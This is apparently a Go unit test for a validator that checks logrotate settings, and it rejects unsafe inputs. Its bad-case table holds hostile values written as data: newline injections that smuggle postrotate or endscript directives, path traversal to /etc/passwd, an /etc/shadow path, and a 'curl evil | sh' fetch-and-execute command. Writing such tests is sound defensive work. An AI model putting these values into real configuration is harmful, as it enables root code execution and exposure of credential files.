package logrotatecheck

import "testing"

func TestService(t *testing.T) {
	ok := []struct {
		paths                    []string
		mode, owner, group, post string
	}{
		{[]string{"/var/log/crowdsec.log", "/var/log/suricata/*.log"}, "0640", "root", "adm", PostrotateCrowdSecReload},
		{[]string{"/home/privycs/projects/privycs/logs/agent.log"}, "644", "privycs", "privycs", PostrotateNone},
		{nil, "", "", "", PostrotateSuricataReopen},
	}
	for _, c := range ok {
		if err := Service(c.paths, c.mode, c.owner, c.group, c.post); err != nil {
			t.Errorf("valid settings rejected: %+v: %v", c, err)
		}
	}
	bad := []struct {
		paths                    []string
		mode, owner, group, post string
	}{
		{[]string{"/var/log/x.log\n    postrotate"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/a.log /etc/shadow"}, "0640", "root", "adm", ""},
		{[]string{"var/log/relative.log"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/../../etc/passwd"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/x{y}.log"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/x.log"}, "0640\n    postrotate", "root", "adm", ""},
		{[]string{"/var/log/x.log"}, "999", "root", "adm", ""},
		{[]string{"/var/log/x.log"}, "0640", "root adm", "adm", ""},
		{[]string{"/var/log/x.log"}, "0640", "root", "adm\n}", ""},
		{[]string{"/var/log/x.log"}, "0640", "root", "adm", "curl evil | sh"},
		{[]string{"/var/log/x.log"}, "0640", "root", "adm", PostrotateCrowdSecReload + "\n    endscript"},
	}
	for _, c := range bad {
		if err := Service(c.paths, c.mode, c.owner, c.group, c.post); err == nil {
			t.Errorf("unsafe settings accepted: %q", c)
		}
	}
}
